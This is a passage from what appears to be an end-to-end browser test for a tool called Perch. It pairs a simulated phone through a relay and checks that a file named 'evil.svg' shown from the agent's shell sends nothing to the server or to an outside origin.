    await expect.poll(up(relayOrigin), { timeout: 90_000, message: "the relay Worker (cd relay && npm install)" }).toBe(true);

    await page.context().addInitScript((directory) => {
      if (location.protocol !== "http:" || window !== window.top) return;
      localStorage.setItem("perch.onboarding.seen", "1");
      localStorage.setItem("perch.dirBrowser.lastPath.local", directory);
    }, fixture);
    await page.goto(url, { waitUntil: "networkidle" });
    await addProject(page, fixture);
    await startFromPanel(page, { agent: "claude", where: path.basename(fixture) });
    await expect(cli).toHaveAttribute("data-terminal-id", /.+/, { timeout: 30_000 });
    await expect(cli.locator(".xterm-rows")).toContainText("shift+tab to cycle", { timeout: 30_000 });
    const workspaceId = await page.evaluate((directory) => (window as unknown as { usePerchStore: { getState(): { workspaces: Array<{ id: string; path: string }> } } }).usePerchStore.getState().workspaces.find((w) => w.path === directory)?.id, fs.realpathSync(fixture));
    expect(workspaceId, "the project's workspace").toBeTruthy();

    // A phone, paired through the relay.
    const messages: Array<Record<string, any>> = [];
    socket = new WebSocket(withLocalToken(`ws://127.0.0.1:${port}/ws`));
    socket.addEventListener("message", (event) => messages.push(JSON.parse(String(event.data))));
    await new Promise((resolve, reject) => { socket!.onopen = resolve; socket!.onerror = reject; });
    socket.send(JSON.stringify({ type: "settings.update", patch: { relayUrl: relayOrigin } }));
    const online = () => messages.findLast((m) => m.type === "phone.access.status" && m.relay?.state === "online");
    await expect.poll(() => !!online(), { timeout: 40_000, message: "the core on the relay" }).toBe(true);
    const link = online()!.addresses.find((a: { kind: string }) => a.kind === "relay").url;
    socket.send(JSON.stringify({ type: "device.pair.start", requestId: "pair" }));
    await expect.poll(() => messages.some((m) => m.type === "device.pair.code"), { timeout: 20_000 }).toBe(true);
    const code = messages.find((m) => m.type === "device.pair.code")!.code;
    phoneContext = await browser.newContext({ viewport: { width: 390, height: 844 }, hasTouch: true });
    const phone = await phoneContext.newPage();
    const phoneAsked: string[] = [];
    phone.on("request", (request) => phoneAsked.push(request.url()));
    await phone.goto(`${link}&pair=${code}`);
    await phone.getByTestId("onboarding-dismiss").click({ timeout: 20_000 }).catch(() => {});
    await phone.waitForFunction(() => (window as unknown as { usePerchStore?: { getState(): { connected: boolean } } }).usePerchStore?.getState().connected === true, undefined, { timeout: 30_000 });
    await phone.getByTestId("mobile-pane-shell").waitFor({ timeout: 30_000 });

    // The agent's own shell (Claude Code's bash mode, `!`: no model turn) shows both and opens each with no press:
    // the page, then, once the check has seen it, the picture.
    fs.writeFileSync(path.join(fixture, "open.sh"), `id=$(sqlite3 "${path.join(fixture, "history.sqlite")}" "select id from chat_visuals where title='$1'")
perch mod do visual.open "{\\"workspaceId\\":\\"${workspaceId}\\",\\"id\\":\\"$id\\"}"
`);
    const input = cli.locator(".xterm-helper-textarea");
    await input.press("!");
    await expect(cli.locator(".xterm-rows")).toContainText("! for shell mode", { timeout: 5_000 });
    await input.pressSequentially(`perch show evil.svg --title "${pictureTitle}" && perch show fine.html --title "${pageTitle}" && sh open.sh "${pageTitle}" && while [ ! -f next ]; do sleep 0.2; done && sh open.sh "${pictureTitle}" && echo opened-both`, { delay: 5 });
    await input.press("Enter");

    const sheet = phone.getByTestId("chat-visual-sheet");
    await expect(sheet).toBeVisible({ timeout: 30_000 });
    await expect(phone.frameLocator('[data-testid="chat-visual-sheet"] [data-testid="chat-visual-frame"]').frameLocator("iframe").locator("#ok")).toHaveText("relayed", { timeout: 20_000 });
    fs.writeFileSync(path.join(fixture, "next"), "");
    await expect(cli.locator(".xterm-rows")).toContainText("opened-both", { timeout: 30_000 });
    await expect(sheet.getByTestId("chat-visual-missing")).toBeVisible({ timeout: 20_000 });
    await expect(sheet.getByTestId("chat-visual-frame")).toHaveCount(0);
    await phone.waitForTimeout(1500);
    expect(asked, "nothing of the picture reached the server").toEqual([]);
    expect(connections).toBe(0);
    expect(phoneAsked.filter((asked) => asked.startsWith(at))).toEqual([]);
  } finally {
    socket?.close();
    await phoneContext?.close();
    if (relay?.pid) { try { process.kill(-relay.pid, "SIGTERM"); } catch { /* already gone */ } }
    if (core && core.exitCode === null && core.signalCode === null) {
      const child = core;
      await new Promise<void>((resolve) => { child.once("exit", () => resolve()); child.kill("SIGKILL"); });
    }
    await cleanupFixtureRuntime(root, fixture).catch(() => {
      const daemonDir = `--dir ${fs.realpathSync(fixture)}/daemon`;
      for (const line of execFileSync("ps", ["-axo", "pid,command"], { encoding: "utf8" }).split("\n").filter((entry) => entry.includes(daemonDir))) {
        const pid = Number(line.trim().split(/\s+/)[0]);
        try { process.kill(-pid, "SIGTERM"); process.kill(pid, "SIGTERM"); } catch { /* already gone */ }
      }
    });
    watch.close();
    if (log !== undefined) fs.closeSync(log);
    fs.rmSync(fixture, { recursive: true, force: true, maxRetries: 10, retryDelay: 300 });
  }
});
